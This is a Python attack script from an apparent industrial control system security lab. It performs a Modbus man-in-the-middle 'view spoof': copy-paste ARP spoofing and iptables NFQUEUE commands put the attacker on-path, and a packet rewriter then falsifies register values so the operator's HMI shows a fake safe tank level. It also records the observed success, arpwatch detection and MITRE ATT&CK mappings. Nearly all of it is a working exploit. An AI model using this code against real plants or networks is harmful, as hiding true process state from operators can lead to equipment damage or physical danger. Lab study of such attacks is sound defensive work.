#!/usr/bin/env python3
"""
Attack 4 — Man-in-the-Middle View Spoof            [RESULT: SUCCEEDS]

Falsify the operator's view by rewriting Modbus RESPONSES in transit — the
reporting-path attack that Attack 2 could not achieve at the register. The
controller keeps the truth; only the HMI is deceived. Exploits Modbus's lack
of message integrity.

This script is the packet rewriter (NFQUEUE handler). It runs AFTER you have
put Kali on-path with ARP spoofing and queued the Pi->HMI responses. Full
setup (copy/paste):

    # 1) become the man in the middle (two directions)
    sudo sysctl -w net.ipv4.ip_forward=1
    sudo arpspoof -i eth0 -t 192.168.50.30 192.168.50.20 &   # lie to the HMI
    sudo arpspoof -i eth0 -t 192.168.50.20 192.168.50.30 &   # lie to the Pi
    # 2) hand the Pi->HMI Modbus responses to this script
    sudo iptables -I FORWARD -p tcp --sport 502 -j NFQUEUE --queue-num 1
    # 3) run the rewriter
    sudo python3 attack4_mitm_level_spoof.py
    # teardown:
    sudo iptables -D FORWARD -p tcp --sport 502 -j NFQUEUE --queue-num 1
    sudo pkill arpspoof ; sudo sysctl -w net.ipv4.ip_forward=0

Observed: the Mango HMI showed 70 mm / 27% while a direct read of the Pi
showed the true ~73 mm. Detected at the ARP layer by arpwatch (not by the
Modbus rules) — see security/defense/arpwatch.

MITRE ATT&CK for ICS: T0830 Adversary-in-the-Middle,
                      T0832 Manipulation of View, T0856 Spoof Reporting Message.

Requires: scapy, netfilterqueue  (pip install -r ../requirements.txt)
RESPONSIBLE USE: isolated LogicLeak lab (192.168.50.0/24) only.
"""
from netfilterqueue import NetfilterQueue
from scapy.all import IP, TCP, Raw

FAKE_LEVEL_MM  = 70     # "safe" level shown to the operator
FAKE_LEVEL_PCT = 27     # matching percent (holding reg 1)


def handle(pkt):
    ip = IP(pkt.get_payload())
    if ip.haslayer(TCP) and ip.haslayer(Raw) and ip[TCP].sport == 502:
        data = bytearray(bytes(ip[Raw].load))
        # Modbus/TCP ADU: [0:2]txn [2:4]proto [4:6]len [6]unit [7]func
        if len(data) >= 11 and data[7] == 0x03:      # FC03 read-holding-registers response
            bytecount = data[8]                        # [9:9+bytecount] = register bytes
            if bytecount >= 2:                         # reg 0 = LEVEL_MM
                data[9]  = (FAKE_LEVEL_MM  >> 8) & 0xFF
                data[10] =  FAKE_LEVEL_MM        & 0xFF
            if bytecount >= 4:                         # reg 1 = LEVEL_PCT
                data[11] = (FAKE_LEVEL_PCT >> 8) & 0xFF
                data[12] =  FAKE_LEVEL_PCT        & 0xFF
            ip[Raw].load = bytes(data)
            # same payload length -> TCP seq/ack stay valid; drop checksums to recompute
            del ip[IP].len, ip[IP].chksum, ip[TCP].chksum
            pkt.set_payload(bytes(ip))
    pkt.accept()


def main():
    nfq = NetfilterQueue()
    nfq.bind(1, handle)
    print("[*] MITM level spoof running on NFQUEUE 1 — Ctrl+C to stop")
    try:
        nfq.run()
    except KeyboardInterrupt:
        print("\n[*] stopping")
        nfq.unbind()


if __name__ == "__main__":
    main()
